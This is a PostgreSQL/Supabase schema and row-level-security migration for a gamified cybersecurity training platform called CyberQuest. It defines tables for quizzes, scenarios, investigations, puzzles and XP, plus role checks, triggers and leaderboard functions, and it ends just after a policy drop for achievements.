-- ============================================================================
-- CyberQuest Database Schema (001_schema.sql)
-- PostgreSQL / Supabase
-- ============================================================================

CREATE EXTENSION IF NOT EXISTS "pgcrypto";

-- 1. Profiles (private + public progression metadata)
CREATE TABLE IF NOT EXISTS public.profiles (
  id uuid PRIMARY KEY REFERENCES auth.users(id) ON DELETE CASCADE,
  email text,
  username text UNIQUE NOT NULL,
  full_name text,
  avatar_url text,
  college_name text,
  skill_level text NOT NULL DEFAULT 'Beginner'
    CHECK (skill_level IN ('Beginner', 'Intermediate', 'Advanced', 'Expert')),
  bio text,
  total_xp integer NOT NULL DEFAULT 0 CHECK (total_xp >= 0),
  current_level integer NOT NULL DEFAULT 1 CHECK (current_level BETWEEN 1 AND 8),
  is_suspended boolean NOT NULL DEFAULT false,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS profiles_total_xp_idx ON public.profiles (total_xp DESC);
CREATE INDEX IF NOT EXISTS profiles_college_idx ON public.profiles (college_name);

-- 2. Roles (strictly separated from profiles for RBAC & Super Admin)
CREATE TABLE IF NOT EXISTS public.roles (
  user_id uuid PRIMARY KEY REFERENCES auth.users(id) ON DELETE CASCADE,
  role text NOT NULL DEFAULT 'user'
    CHECK (role IN ('user', 'admin', 'super_admin')),
  assigned_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS roles_role_idx ON public.roles (role);

-- 3. Quizzes
CREATE TABLE IF NOT EXISTS public.quizzes (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  description text NOT NULL,
  category text NOT NULL,
  difficulty text NOT NULL CHECK (difficulty IN ('Beginner', 'Intermediate', 'Advanced')),
  time_limit_seconds integer NOT NULL DEFAULT 300 CHECK (time_limit_seconds > 0),
  xp_reward integer NOT NULL DEFAULT 100 CHECK (xp_reward >= 0),
  is_published boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS quizzes_category_idx ON public.quizzes (category);
CREATE INDEX IF NOT EXISTS quizzes_published_idx ON public.quizzes (is_published);

-- 4. Questions (answers/explanations protected from direct client SELECT)
CREATE TABLE IF NOT EXISTS public.questions (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  quiz_id uuid NOT NULL REFERENCES public.quizzes(id) ON DELETE CASCADE,
  question_type text NOT NULL CHECK (question_type IN ('multiple_choice', 'true_false', 'scenario')),
  prompt text NOT NULL,
  context_snippet text,
  options jsonb NOT NULL DEFAULT '[]'::jsonb,
  correct_answer text NOT NULL,
  explanation text NOT NULL,
  points integer NOT NULL DEFAULT 10 CHECK (points > 0),
  order_index integer NOT NULL DEFAULT 0,
  created_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS questions_quiz_order_idx ON public.questions (quiz_id, order_index);

-- 5. Quiz Attempts
CREATE TABLE IF NOT EXISTS public.quiz_attempts (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  user_id uuid NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
  quiz_id uuid NOT NULL REFERENCES public.quizzes(id) ON DELETE CASCADE,
  score integer NOT NULL CHECK (score >= 0),
  max_score integer NOT NULL CHECK (max_score > 0),
  percentage numeric(5,2) NOT NULL CHECK (percentage >= 0 AND percentage <= 100),
  passed boolean NOT NULL DEFAULT false,
  time_taken_seconds integer NOT NULL DEFAULT 0 CHECK (time_taken_seconds >= 0),
  answers jsonb NOT NULL DEFAULT '{}'::jsonb,
  xp_awarded integer NOT NULL DEFAULT 0 CHECK (xp_awarded >= 0),
  completed_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS quiz_attempts_user_idx ON public.quiz_attempts (user_id, completed_at DESC);
CREATE INDEX IF NOT EXISTS quiz_attempts_quiz_idx ON public.quiz_attempts (quiz_id);

-- 6. Real-World Cyber Scenarios
CREATE TABLE IF NOT EXISTS public.scenarios (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  category text NOT NULL,
  difficulty text NOT NULL CHECK (difficulty IN ('Beginner', 'Intermediate', 'Advanced')),
  summary text NOT NULL,
  incident_description text NOT NULL,
  environment_data jsonb NOT NULL DEFAULT '{}'::jsonb,
  steps jsonb NOT NULL DEFAULT '[]'::jsonb,
  final_verdict text NOT NULL,
  detailed_explanation text NOT NULL,
  xp_reward integer NOT NULL DEFAULT 150 CHECK (xp_reward >= 0),
  is_published boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS scenarios_published_idx ON public.scenarios (is_published);

-- 7. Mystery & Detective Investigations
CREATE TABLE IF NOT EXISTS public.investigations (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  case_number text UNIQUE NOT NULL,
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  category text NOT NULL,
  difficulty text NOT NULL CHECK (difficulty IN ('Beginner', 'Intermediate', 'Advanced')),
  briefing text NOT NULL,
  suspects jsonb NOT NULL DEFAULT '[]'::jsonb,
  timeline_events jsonb NOT NULL DEFAULT '[]'::jsonb,
  hints jsonb NOT NULL DEFAULT '[]'::jsonb,
  solution jsonb NOT NULL,
  xp_reward integer NOT NULL DEFAULT 200 CHECK (xp_reward >= 0),
  is_published boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

-- 8. Investigation Evidence
CREATE TABLE IF NOT EXISTS public.investigation_evidence (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  investigation_id uuid NOT NULL REFERENCES public.investigations(id) ON DELETE CASCADE,
  title text NOT NULL,
  evidence_type text NOT NULL CHECK (evidence_type IN ('log', 'email', 'file', 'network', 'metadata')),
  source text NOT NULL,
  timestamp_label text NOT NULL,
  content text NOT NULL,
  metadata jsonb NOT NULL DEFAULT '{}'::jsonb,
  clue_summary text,
  is_key_evidence boolean NOT NULL DEFAULT false,
  order_index integer NOT NULL DEFAULT 0,
  created_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS investigation_evidence_inv_idx
  ON public.investigation_evidence (investigation_id, order_index);

-- 9. Cybersecurity Puzzles
CREATE TABLE IF NOT EXISTS public.puzzles (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  category text NOT NULL,
  difficulty text NOT NULL CHECK (difficulty IN ('Easy', 'Medium', 'Hard')),
  prompt text NOT NULL,
  workspace_data jsonb NOT NULL DEFAULT '{}'::jsonb,
  hint text NOT NULL,
  accepted_answers jsonb NOT NULL DEFAULT '[]'::jsonb,
  solution_explanation text NOT NULL,
  base_points integer NOT NULL DEFAULT 100 CHECK (base_points > 0),
  is_published boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS puzzles_category_idx ON public.puzzles (category);

-- 10. Challenge Submissions (Scenarios, Investigations, Puzzles, Monthly)
CREATE TABLE IF NOT EXISTS public.challenge_submissions (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  user_id uuid NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
  challenge_type text NOT NULL CHECK (challenge_type IN ('task', 'scenario', 'investigation', 'puzzle', 'monthly')),
  challenge_id uuid NOT NULL,
  status text NOT NULL DEFAULT 'in_progress' CHECK (status IN ('in_progress', 'completed')),
  attempts integer NOT NULL DEFAULT 0 CHECK (attempts >= 0),
  hints_used integer NOT NULL DEFAULT 0 CHECK (hints_used >= 0),
  progress_data jsonb NOT NULL DEFAULT '{}'::jsonb,
  score integer NOT NULL DEFAULT 0 CHECK (score >= 0),
  xp_awarded integer NOT NULL DEFAULT 0 CHECK (xp_awarded >= 0),
  completed_at timestamptz,
  created_at timestamptz NOT NULL DEFAULT now(),
  updated_at timestamptz NOT NULL DEFAULT now(),
  UNIQUE (user_id, challenge_type, challenge_id)
);

CREATE INDEX IF NOT EXISTS challenge_submissions_user_idx
  ON public.challenge_submissions (user_id, challenge_type, status);

-- 11. Monthly Challenges & Competitions
CREATE TABLE IF NOT EXISTS public.monthly_challenges (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  month_label text NOT NULL,
  description text NOT NULL,
  difficulty text NOT NULL CHECK (difficulty IN ('Beginner', 'Intermediate', 'Advanced')),
  challenge_payload jsonb NOT NULL DEFAULT '{}'::jsonb,
  solution_payload jsonb NOT NULL DEFAULT '{}'::jsonb,
  starts_at timestamptz NOT NULL,
  ends_at timestamptz NOT NULL,
  xp_reward integer NOT NULL DEFAULT 500 CHECK (xp_reward >= 0),
  badge_slug text,
  winner_user_id uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  is_featured boolean NOT NULL DEFAULT false,
  is_published boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now()
);

-- 12. XP Transactions (immutable ledger with duplicate-reward protection)
CREATE TABLE IF NOT EXISTS public.xp_transactions (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  user_id uuid NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
  amount integer NOT NULL,
  source_type text NOT NULL CHECK (
    source_type IN (
      'task',
      'quiz',
      'scenario',
      'investigation',
      'puzzle',
      'monthly',
      'monthly_mini',
      'streak',
      'achievement',
      'admin_adjustment'
    )
  ),
  source_id uuid,
  sub_key text NOT NULL DEFAULT '',
  description text NOT NULL,
  created_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS xp_transactions_user_created_idx
  ON public.xp_transactions (user_id, created_at DESC);

CREATE UNIQUE INDEX IF NOT EXISTS xp_tx_unique_completion_idx
  ON public.xp_transactions (user_id, source_type, source_id, sub_key)
  WHERE source_type IN ('task', 'quiz', 'scenario', 'investigation', 'puzzle', 'monthly', 'monthly_mini', 'achievement')
    AND source_id IS NOT NULL;

-- 18. Guided Training Tasks (Beginner -> Intermediate -> Advanced)
CREATE TABLE IF NOT EXISTS public.tasks (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  slug text UNIQUE NOT NULL,
  tier text NOT NULL CHECK (tier IN ('Beginner', 'Intermediate', 'Advanced')),
  category text NOT NULL,
  objective text NOT NULL,
  instructions text NOT NULL,
  lab_artifact text,
  verification_question text NOT NULL,
  accepted_answers jsonb NOT NULL DEFAULT '[]'::jsonb,
  hint text NOT NULL,
  explanation text NOT NULL,
  xp_reward integer NOT NULL DEFAULT 75 CHECK (xp_reward >= 0),
  order_index integer NOT NULL DEFAULT 0,
  is_published boolean NOT NULL DEFAULT true,
  created_at timestamptz NOT NULL DEFAULT now()
);

CREATE INDEX IF NOT EXISTS tasks_tier_order_idx ON public.tasks (tier, order_index);

-- 13. Achievements
CREATE TABLE IF NOT EXISTS public.achievements (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  slug text UNIQUE NOT NULL,
  title text NOT NULL,
  description text NOT NULL,
  icon text NOT NULL DEFAULT 'Award',
  category text NOT NULL,
  xp_bonus integer NOT NULL DEFAULT 50 CHECK (xp_bonus >= 0),
  criteria_type text NOT NULL,
  criteria_value integer NOT NULL DEFAULT 1,
  created_at timestamptz NOT NULL DEFAULT now()
);

-- 14. User Achievements
CREATE TABLE IF NOT EXISTS public.user_achievements (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  user_id uuid NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
  achievement_id uuid NOT NULL REFERENCES public.achievements(id) ON DELETE CASCADE,
  unlocked_at timestamptz NOT NULL DEFAULT now(),
  UNIQUE (user_id, achievement_id)
);

CREATE INDEX IF NOT EXISTS user_achievements_user_idx ON public.user_achievements (user_id);

-- 15. User Streaks
CREATE TABLE IF NOT EXISTS public.user_streaks (
  user_id uuid PRIMARY KEY REFERENCES auth.users(id) ON DELETE CASCADE,
  current_streak integer NOT NULL DEFAULT 0 CHECK (current_streak >= 0),
  longest_streak integer NOT NULL DEFAULT 0 CHECK (longest_streak >= 0),
  last_active_date date,
  active_dates jsonb NOT NULL DEFAULT '[]'::jsonb,
  updated_at timestamptz NOT NULL DEFAULT now()
);

-- 16. Announcements
CREATE TABLE IF NOT EXISTS public.announcements (
  id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  title text NOT NULL,
  body text NOT NULL,
  severity text NOT NULL DEFAULT 'info'
    CHECK (severity IN ('info', 'competition', 'security', 'maintenance')),
  is_pinned boolean NOT NULL DEFAULT false,
  is_active boolean NOT NULL DEFAULT true,
  created_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  created_at timestamptz NOT NULL DEFAULT now()
);

-- 17. Leaderboard Settings (managed by Super Admin)
CREATE TABLE IF NOT EXISTS public.leaderboard_settings (
  id integer PRIMARY KEY DEFAULT 1 CHECK (id = 1),
  season_name text NOT NULL DEFAULT 'Season 1: Genesis Ops',
  scoring_rules_summary text NOT NULL DEFAULT 'Rankings are computed directly from verified server-side XP transactions. Duplicate completions do not grant extra XP.',
  show_college_leaderboard boolean NOT NULL DEFAULT true,
  min_xp_to_rank integer NOT NULL DEFAULT 0 CHECK (min_xp_to_rank >= 0),
  updated_by uuid REFERENCES auth.users(id) ON DELETE SET NULL,
  updated_at timestamptz NOT NULL DEFAULT now()
);

INSERT INTO public.leaderboard_settings (id) VALUES (1) ON CONFLICT (id) DO NOTHING;

-- ============================================================================
-- CyberQuest Security Functions, Triggers & Row Level Security (002_rls_and_functions.sql)
-- ============================================================================

-- Level computation matching CyberQuest progression tiers
CREATE OR REPLACE FUNCTION public.compute_level(xp integer)
RETURNS integer
LANGUAGE plpgsql
IMMUTABLE
AS $$
BEGIN
  IF xp >= 5500 THEN RETURN 8;
  ELSIF xp >= 3900 THEN RETURN 7;
  ELSIF xp >= 2700 THEN RETURN 6;
  ELSIF xp >= 1800 THEN RETURN 5;
  ELSIF xp >= 1100 THEN RETURN 4;
  ELSIF xp >= 600 THEN RETURN 3;
  ELSIF xp >= 250 THEN RETURN 2;
  ELSE RETURN 1;
  END IF;
END;
$$;

-- Role lookup helpers (SECURITY DEFINER to avoid recursive RLS)
CREATE OR REPLACE FUNCTION public.get_user_role(uid uuid DEFAULT auth.uid())
RETURNS text
LANGUAGE sql
STABLE
SECURITY DEFINER
SET search_path = public
AS $$
  SELECT COALESCE(
    (SELECT role FROM public.roles WHERE user_id = uid LIMIT 1),
    'user'
  );
$$;

CREATE OR REPLACE FUNCTION public.is_admin(uid uuid DEFAULT auth.uid())
RETURNS boolean
LANGUAGE sql
STABLE
SECURITY DEFINER
SET search_path = public
AS $$
  SELECT EXISTS (
    SELECT 1 FROM public.roles
    WHERE user_id = uid AND role IN ('admin', 'super_admin')
  );
$$;

CREATE OR REPLACE FUNCTION public.is_super_admin(uid uuid DEFAULT auth.uid())
RETURNS boolean
LANGUAGE sql
STABLE
SECURITY DEFINER
SET search_path = public
AS $$
  SELECT EXISTS (
    SELECT 1 FROM public.roles
    WHERE user_id = uid AND role = 'super_admin'
  );
$$;

-- Updated_at trigger helper
CREATE OR REPLACE FUNCTION public.set_updated_at()
RETURNS trigger
LANGUAGE plpgsql
AS $$
BEGIN
  NEW.updated_at = now();
  RETURN NEW;
END;
$$;

DROP TRIGGER IF EXISTS profiles_updated_at ON public.profiles;
CREATE TRIGGER profiles_updated_at BEFORE UPDATE ON public.profiles
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS roles_updated_at ON public.roles;
CREATE TRIGGER roles_updated_at BEFORE UPDATE ON public.roles
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS quizzes_updated_at ON public.quizzes;
CREATE TRIGGER quizzes_updated_at BEFORE UPDATE ON public.quizzes
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS scenarios_updated_at ON public.scenarios;
CREATE TRIGGER scenarios_updated_at BEFORE UPDATE ON public.scenarios
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS investigations_updated_at ON public.investigations;
CREATE TRIGGER investigations_updated_at BEFORE UPDATE ON public.investigations
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS puzzles_updated_at ON public.puzzles;
CREATE TRIGGER puzzles_updated_at BEFORE UPDATE ON public.puzzles
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

DROP TRIGGER IF EXISTS challenge_submissions_updated_at ON public.challenge_submissions;
CREATE TRIGGER challenge_submissions_updated_at BEFORE UPDATE ON public.challenge_submissions
  FOR EACH ROW EXECUTE FUNCTION public.set_updated_at();

-- Prevent client-side tampering of XP, level, email, or suspension status on profiles
CREATE OR REPLACE FUNCTION public.guard_profile_sensitive_columns()
RETURNS trigger
LANGUAGE plpgsql
SECURITY DEFINER
SET search_path = public
AS $$
DECLARE
  jwt_role text := current_setting('request.jwt.claim.role', true);
BEGIN
  IF jwt_role = 'service_role' OR pg_trigger_depth() > 0 THEN
    RETURN NEW;
  END IF;

  IF NOT public.is_super_admin(auth.uid()) THEN
    NEW.total_xp := OLD.total_xp;
    NEW.current_level := OLD.current_level;
    NEW.is_suspended := OLD.is_suspended;
    NEW.email := OLD.email;
  END IF;

  RETURN NEW;
END;
$$;

DROP TRIGGER IF EXISTS profiles_guard_sensitive ON public.profiles;
CREATE TRIGGER profiles_guard_sensitive
  BEFORE UPDATE ON public.profiles
  FOR EACH ROW EXECUTE FUNCTION public.guard_profile_sensitive_columns();

-- Sync total_xp and current_level automatically whenever an xp_transaction is inserted
CREATE OR REPLACE FUNCTION public.sync_profile_xp_from_ledger()
RETURNS trigger
LANGUAGE plpgsql
SECURITY DEFINER
SET search_path = public
AS $$
DECLARE
  new_total integer;
BEGIN
  SELECT GREATEST(0, COALESCE(SUM(amount), 0))::integer
    INTO new_total
    FROM public.xp_transactions
    WHERE user_id = NEW.user_id;

  UPDATE public.profiles
    SET total_xp = new_total,
        current_level = public.compute_level(new_total),
        updated_at = now()
    WHERE id = NEW.user_id;

  RETURN NEW;
END;
$$;

DROP TRIGGER IF EXISTS xp_transactions_sync_profile ON public.xp_transactions;
CREATE TRIGGER xp_transactions_sync_profile
  AFTER INSERT ON public.xp_transactions
  FOR EACH ROW EXECUTE FUNCTION public.sync_profile_xp_from_ledger();

-- Auto-provision profile, default 'user' role, and streak row on auth.users signup
-- NEVER reads a role from user metadata so users cannot self-assign admin privileges
CREATE OR REPLACE FUNCTION public.handle_new_user()
RETURNS trigger
LANGUAGE plpgsql
SECURITY DEFINER
SET search_path = public
AS $$
DECLARE
  raw_username text;
  final_username text;
  raw_full_name text;
  raw_college text;
  raw_skill text;
BEGIN
  raw_username := NULLIF(trim(COALESCE(NEW.raw_user_meta_data->>'username', '')), '');
  IF raw_username IS NULL THEN
    raw_username := split_part(COALESCE(NEW.email, 'agent'), '@', 1);
  END IF;
  raw_username := regexp_replace(lower(raw_username), '[^a-z0-9_.-]', '', 'g');
  IF length(raw_username) < 3 THEN
    raw_username := 'agent_' || substr(NEW.id::text, 1, 6);
  END IF;

  final_username := raw_username;
  IF EXISTS (SELECT 1 FROM public.profiles WHERE username = final_username) THEN
    final_username := raw_username || '_' || substr(NEW.id::text, 1, 4);
  END IF;

  raw_full_name := NULLIF(trim(COALESCE(NEW.raw_user_meta_data->>'full_name', '')), '');
  raw_college := NULLIF(trim(COALESCE(NEW.raw_user_meta_data->>'college_name', '')), '');
  raw_skill := COALESCE(NEW.raw_user_meta_data->>'skill_level', 'Beginner');
  IF raw_skill NOT IN ('Beginner', 'Intermediate', 'Advanced', 'Expert') THEN
    raw_skill := 'Beginner';
  END IF;

  INSERT INTO public.profiles (id, email, username, full_name, college_name, skill_level)
  VALUES (NEW.id, NEW.email, final_username, raw_full_name, raw_college, raw_skill)
  ON CONFLICT (id) DO NOTHING;

  INSERT INTO public.roles (user_id, role)
  VALUES (NEW.id, 'user')
  ON CONFLICT (user_id) DO NOTHING;

  INSERT INTO public.user_streaks (user_id, current_streak, longest_streak)
  VALUES (NEW.id, 0, 0)
  ON CONFLICT (user_id) DO NOTHING;

  RETURN NEW;
END;
$$;

DROP TRIGGER IF EXISTS on_auth_user_created ON auth.users;
CREATE TRIGGER on_auth_user_created
  AFTER INSERT ON auth.users
  FOR EACH ROW EXECUTE FUNCTION public.handle_new_user();

-- Safe public leaderboard RPC (never exposes email or private settings)
CREATE OR REPLACE FUNCTION public.get_leaderboard(
  p_scope text DEFAULT 'global',
  p_limit integer DEFAULT 50
)
RETURNS TABLE (
  user_id uuid,
  username text,
  full_name text,
  avatar_url text,
  college_name text,
  skill_level text,
  total_xp integer,
  current_level integer,
  monthly_xp bigint,
  current_streak integer,
  rank bigint
)
LANGUAGE sql
STABLE
SECURITY DEFINER
SET search_path = public
AS $$
  WITH month_bounds AS (
    SELECT date_trunc('month', now()) AS month_start
  ),
  monthly_totals AS (
    SELECT
      xt.user_id,
      COALESCE(SUM(xt.amount), 0)::bigint AS m_xp
    FROM public.xp_transactions xt, month_bounds mb
    WHERE xt.created_at >= mb.month_start
    GROUP BY xt.user_id
  ),
  settings AS (
    SELECT min_xp_to_rank FROM public.leaderboard_settings WHERE id = 1
  ),
  ranked AS (
    SELECT
      p.id AS user_id,
      p.username,
      p.full_name,
      p.avatar_url,
      p.college_name,
      p.skill_level,
      p.total_xp,
      p.current_level,
      COALESCE(mt.m_xp, 0)::bigint AS monthly_xp,
      COALESCE(us.current_streak, 0) AS current_streak
    FROM public.profiles p
    LEFT JOIN monthly_totals mt ON mt.user_id = p.id
    LEFT JOIN public.user_streaks us ON us.user_id = p.id
    CROSS JOIN settings s
    WHERE p.is_suspended = false
      AND p.total_xp >= s.min_xp_to_rank
  )
  SELECT
    r.user_id,
    r.username,
    r.full_name,
    r.avatar_url,
    r.college_name,
    r.skill_level,
    r.total_xp,
    r.current_level,
    r.monthly_xp,
    r.current_streak,
    CASE
      WHEN p_scope = 'monthly' THEN ROW_NUMBER() OVER (ORDER BY r.monthly_xp DESC, r.total_xp DESC, r.username ASC)
      ELSE ROW_NUMBER() OVER (ORDER BY r.total_xp DESC, r.monthly_xp DESC, r.username ASC)
    END AS rank
  FROM ranked r
  ORDER BY
    CASE WHEN p_scope = 'monthly' THEN r.monthly_xp ELSE r.total_xp::bigint END DESC,
    r.total_xp DESC,
    r.username ASC
  LIMIT GREATEST(1, LEAST(p_limit, 100));
$$;

CREATE OR REPLACE FUNCTION public.get_college_leaderboard(p_limit integer DEFAULT 25)
RETURNS TABLE (
  college_name text,
  member_count bigint,
  total_xp bigint,
  avg_xp numeric,
  rank bigint
)
LANGUAGE sql
STABLE
SECURITY DEFINER
SET search_path = public
AS $$
  SELECT
    p.college_name,
    COUNT(*)::bigint AS member_count,
    COALESCE(SUM(p.total_xp), 0)::bigint AS total_xp,
    ROUND(AVG(p.total_xp), 1) AS avg_xp,
    ROW_NUMBER() OVER (ORDER BY SUM(p.total_xp) DESC, COUNT(*) DESC) AS rank
  FROM public.profiles p
  WHERE p.is_suspended = false
    AND p.college_name IS NOT NULL
    AND trim(p.college_name) <> ''
  GROUP BY p.college_name
  ORDER BY total_xp DESC, member_count DESC
  LIMIT GREATEST(1, LEAST(p_limit, 100));
$$;

-- ============================================================================
-- Enable RLS on ALL tables
-- ============================================================================
ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.roles ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.quizzes ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.questions ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.quiz_attempts ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.scenarios ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.investigations ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.investigation_evidence ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.puzzles ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.challenge_submissions ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.monthly_challenges ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.xp_transactions ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.achievements ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.user_achievements ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.user_streaks ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.announcements ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.leaderboard_settings ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.tasks ENABLE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS "tasks_admin_only" ON public.tasks;
CREATE POLICY "tasks_admin_only" ON public.tasks
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- Profiles RLS
DROP POLICY IF EXISTS "profiles_select_own_or_admin" ON public.profiles;
CREATE POLICY "profiles_select_own_or_admin" ON public.profiles
  FOR SELECT USING (auth.uid() = id OR public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "profiles_update_own_or_super_admin" ON public.profiles;
CREATE POLICY "profiles_update_own_or_super_admin" ON public.profiles
  FOR UPDATE USING (auth.uid() = id OR public.is_super_admin(auth.uid()))
  WITH CHECK (auth.uid() = id OR public.is_super_admin(auth.uid()));

-- Roles RLS (users can read their own role; only super_admin can mutate roles)
DROP POLICY IF EXISTS "roles_select_own_or_admin" ON public.roles;
CREATE POLICY "roles_select_own_or_admin" ON public.roles
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "roles_super_admin_all" ON public.roles;
CREATE POLICY "roles_super_admin_all" ON public.roles
  FOR ALL USING (public.is_super_admin(auth.uid()))
  WITH CHECK (public.is_super_admin(auth.uid()));

-- Quizzes RLS (metadata readable when published; admin full access)
DROP POLICY IF EXISTS "quizzes_select_published_or_admin" ON public.quizzes;
CREATE POLICY "quizzes_select_published_or_admin" ON public.quizzes
  FOR SELECT USING (is_published = true OR public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "quizzes_admin_write" ON public.quizzes;
CREATE POLICY "quizzes_admin_write" ON public.quizzes
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- Questions RLS (admin only directly; students get sanitized questions via server API)
DROP POLICY IF EXISTS "questions_admin_only" ON public.questions;
CREATE POLICY "questions_admin_only" ON public.questions
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- Quiz Attempts RLS (read own or admin; writes via server-side grading API only)
DROP POLICY IF EXISTS "quiz_attempts_select_own_or_admin" ON public.quiz_attempts;
CREATE POLICY "quiz_attempts_select_own_or_admin" ON public.quiz_attempts
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

-- Scenarios, Investigations, Evidence, Puzzles, Monthly Challenges RLS
-- Admin-only direct table access so solutions/answers are never leaked to client queries;
-- authenticated users interact via sanitized Next.js server routes.
DROP POLICY IF EXISTS "scenarios_admin_only" ON public.scenarios;
CREATE POLICY "scenarios_admin_only" ON public.scenarios
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "investigations_admin_only" ON public.investigations;
CREATE POLICY "investigations_admin_only" ON public.investigations
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "investigation_evidence_admin_only" ON public.investigation_evidence;
CREATE POLICY "investigation_evidence_admin_only" ON public.investigation_evidence
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "puzzles_admin_only" ON public.puzzles;
CREATE POLICY "puzzles_admin_only" ON public.puzzles
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

DROP POLICY IF EXISTS "monthly_challenges_admin_only" ON public.monthly_challenges;
CREATE POLICY "monthly_challenges_admin_only" ON public.monthly_challenges
  FOR ALL USING (public.is_admin(auth.uid()))
  WITH CHECK (public.is_admin(auth.uid()));

-- Challenge Submissions RLS (select own or admin; mutations server-side only)
DROP POLICY IF EXISTS "challenge_submissions_select_own_or_admin" ON public.challenge_submissions;
CREATE POLICY "challenge_submissions_select_own_or_admin" ON public.challenge_submissions
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

-- XP Transactions RLS (select own or admin; mutations server-side only)
DROP POLICY IF EXISTS "xp_transactions_select_own_or_admin" ON public.xp_transactions;
CREATE POLICY "xp_transactions_select_own_or_admin" ON public.xp_transactions
  FOR SELECT USING (auth.uid() = user_id OR public.is_admin(auth.uid()));

-- Achievements RLS
DROP POLICY IF EXISTS "achievements_select_all" ON public.achievements;
